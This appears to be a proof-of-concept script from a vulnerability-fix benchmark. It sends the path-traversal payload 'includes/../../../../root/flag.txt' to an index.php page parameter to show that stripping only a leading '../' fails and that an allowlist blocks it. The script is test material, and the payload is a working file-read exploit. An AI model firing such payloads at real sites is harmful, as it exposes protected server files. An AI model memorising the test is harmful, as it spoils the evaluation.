"""Variant (class: path traversal / local file include, CWE-22) - traversal through an existing dir.

Same sink and entry point as the PoC, but the climb starts by descending into a directory that
really exists in the web root (``includes``) before the ``../`` sequence, so the path is
``includes/../../../../root/flag.txt``. On the unfiltered upstream this resolves out of the web root
to the flag (this variant reproduces on the vulnerable build). It is the payload that SURVIVES the
authored bad fix: that fix only strips ``../`` sequences at the START of the value, and this value
starts with ``includes/``, so nothing is stripped and the traversal still reaches the flag -
demonstrating that a leading-only scrub is not a fix. A correct allowlist of permitted pages blocks
it, because ``includes/../../../../root/flag.txt`` is not an allowed page.

Contract: as ``poc_target.py``.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# Descend into the real "includes" dir first; the bad fix only strips a LEADING "../", so this
# value (which does not start with "../") survives it and still climbs to /root/flag.txt.
PAYLOAD = "includes/../../../../root/flag.txt"

url = base + "/index.php?page=" + urllib.parse.quote(PAYLOAD, safe="")
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
